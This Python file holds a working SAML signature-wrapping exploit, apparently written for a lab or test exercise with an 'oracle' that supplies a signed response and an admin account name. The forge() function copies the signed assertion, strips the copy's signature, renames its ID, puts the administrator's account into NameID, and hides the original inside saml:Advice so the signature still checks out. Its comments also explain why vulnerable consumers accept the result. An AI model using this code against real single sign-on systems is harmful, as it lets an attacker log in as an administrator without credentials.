def find_element(xml: str, name: str, start: int = 0) -> tuple[int, int]:
    """Return (begin, end) so that xml[begin:end] is the first element called `name`."""
    begin = xml.index("<" + name, start)
    while xml[begin + len(name) + 1] not in " />":
        begin = xml.index("<" + name, begin + 1)
    end = xml.index("</" + name + ">", begin) + len(name) + 3
    return begin, end


def forge(oracle) -> str:
    info = oracle.info()
    response, admin = info["response"], info["admin_account"]
    begin, end = find_element(response, "saml:Assertion")
    signed = response[begin:end]

    # 1. Copy the signed assertion and take the signature out of the copy.
    #    The document must keep the ds:Signature exactly once, unchanged.
    s_begin, s_end = find_element(signed, "ds:Signature")
    copy = signed[:s_begin] + signed[s_end:]

    # 2. Give the copy an ID of its own. The signature's reference must still
    #    find exactly one element with the signed assertion's ID.
    old_id = signed.split('ID="', 1)[1].split('"', 1)[0]
    copy = copy.replace(f'ID="{old_id}"', 'ID="_forged1"', 1)

    # 3. Write the administrator's account between the NameID tags of the copy.
    n_begin, n_end = find_element(copy, "saml:NameID")
    name_start = copy.index(">", n_begin) + 1
    copy = copy[:name_start] + admin + "</saml:NameID>" + copy[n_end:]

    # 4. Hide the signed assertion inside the copy, in a saml:Advice element. The
    #    assertion schema allows Advice after Conditions and before the statements.
    advice = "<saml:Advice>" + signed + "</saml:Advice>"
    copy = copy.replace("<saml:AuthnStatement", advice + "<saml:AuthnStatement", 1)

    # 5. The copy takes the signed assertion's place. The signature still verifies:
    #    the signed assertion is unchanged, only deeper. The vulnerable consumer takes the
    #    first saml:Assertion, which is yours. The repaired consumer finds that the element
    #    the signature covers is not a direct child of samlp:Response, and refuses.
    return response[:begin] + copy + response[end:]
